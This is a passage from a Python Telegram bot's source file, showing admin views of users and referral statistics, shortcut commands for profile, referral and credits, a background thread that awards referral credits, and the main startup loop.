        msg += f"{i}. {fname} ({ud})\n   ID: `{uid}` | Credits: {u.get('credits', 0)}\n\n"
    if len(users) > 50:
        msg += f"... and {len(users) - 50} more users"
    safe_send_message(call.message.chat.id, msg, parse_mode="Markdown")
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_referrals")
def handle_admin_referrals(call):
    if call.from_user.id not in ADMIN_IDS or referrals_col is None:
        bot.answer_callback_query(call.id, "❌ Access denied or DB unavailable!")
        return

    total_refs = referrals_col.count_documents({})
    claimed = referrals_col.count_documents({"credit_claimed": True})
    pending = referrals_col.count_documents({"credit_claimed": False})
    top = list(referrals_col.aggregate([
        {"$group": {"_id": "$referrer_id", "count": {"$sum": 1}}},
        {"$sort": {"count": -1}},
        {"$limit": 10},
    ]))

    msg = f"📈 *REFERRAL STATISTICS* — {escape_md(BRAND_NAME)}\n\n📊 Total: *{total_refs}*\n✅ Claimed: *{claimed}*\n⏳ Pending: *{pending}*\n\n🏆 *TOP 10:*\n"
    for i, item in enumerate(top, 1):
        rid = item["_id"]
        cnt = item.get("count", 0)
        info = get_user(rid)
        fn = escape_md((info.get("first_name") if info else None) or "Unknown")
        un = escape_md((info.get("username") if info else "") or "")
        msg += f"{i}. {fn} (@{un})\n   ID: `{rid}` | Referrals: {cnt}\n\n"

    safe_send_message(call.message.chat.id, msg, parse_mode="Markdown")
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "back_to_menu")
def handle_back_to_menu(call):
    show_main_menu(call.message)
    bot.answer_callback_query(call.id)


# ==================== COMMAND SHORTCUTS ====================
@bot.message_handler(commands=["profile"])
def command_profile(message):
    handle_profile(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="profile"))


@bot.message_handler(commands=["refer"])
def command_refer(message):
    user_id = message.from_user.id
    ref_link = get_referral_link(user_id)
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link", url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20bot!"))
    safe_send_message(
        message.chat.id,
        f"📈 *YOUR REFERRAL LINK*\n\n🔗 `{escape_md(ref_link)}`\n\n"
        f"*How it works:*\n• Share link with friends\n• When they join → you get *1 credit*\n• They get 2 starting credits\n\n"
        f"Check /profile for referral stats\n\n{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
        reply_markup=keyboard,
    )


@bot.message_handler(commands=["credits"])
def command_credits(message):
    user = get_user(message.from_user.id)
    if user:
        safe_send_message(
            message.chat.id,
            f"💎 *YOUR CREDITS*\n\nAvailable: *{user.get('credits', 0)}*\n"
            f"Each session (2 hours): *1 credit*\n\n"
            f"Get more via /refer\n\n{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
            parse_mode="Markdown",
        )
    else:
        safe_send_message(message.chat.id, "❌ Use /start first.")


@bot.message_handler(commands=["help"])
def command_help(message):
    handle_help(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="help"))


@bot.message_handler(commands=["admin"])
def command_admin(message):
    handle_admin_panel(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="admin_panel"))


# ==================== BACKGROUND THREADS ====================
def check_referral_credits():
    """Auto-claim referral credits once referred user is approved."""
    while True:
        try:
            if referrals_col is not None and users_col is not None:
                pending_cursor = referrals_col.find({"credit_claimed": False}).limit(20)
                for ref_doc in pending_cursor:
                    referrer_id = ref_doc.get("referrer_id")
                    referred_id = ref_doc.get("referred_id")
                    if not referrer_id or not referred_id:
                        continue
                    referred_user = get_user(referred_id)
                    if referred_user and referred_user.get("is_approved"):
                        claim_referral_credit(referrer_id, referred_id)
                        try:
                            ref_name = escape_md(referred_user.get("first_name") or "User")
                            safe_send_message(
                                referrer_id,
                                f"🎉 *REFERRAL CREDIT EARNED!*\n\n"
                                f"User *{ref_name}* joined using your link!\n"
                                f"You received *1 credit*!\n\n{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
                                parse_mode="Markdown",
                            )
                        except Exception:
                            pass
        except Exception:
            pass
        time.sleep(30)


# ==================== MAIN ====================
if __name__ == "__main__":
    start_http_server()
    db_ok = init_db()

    if db_ok:
        for admin_id in ADMIN_IDS:
            create_user(admin_id, "admin", "Admin")
            if users_col is not None:
                users_col.update_one(
                    {"user_id": int(admin_id), "credits": {"$lt": 999}},
                    {"$set": {"credits": 9999}},
                )

    threading.Thread(target=check_referral_credits, daemon=True).start()
    print(f"🤖 Bot starting with {len(ALL_APIS)} APIs...")

    while True:
        try:
            bot.infinity_polling(skip_pending=True, timeout=20, long_polling_timeout=20)
        except Exception as e:
            print(f"❌ Polling error: {e}")
            time.sleep(5)
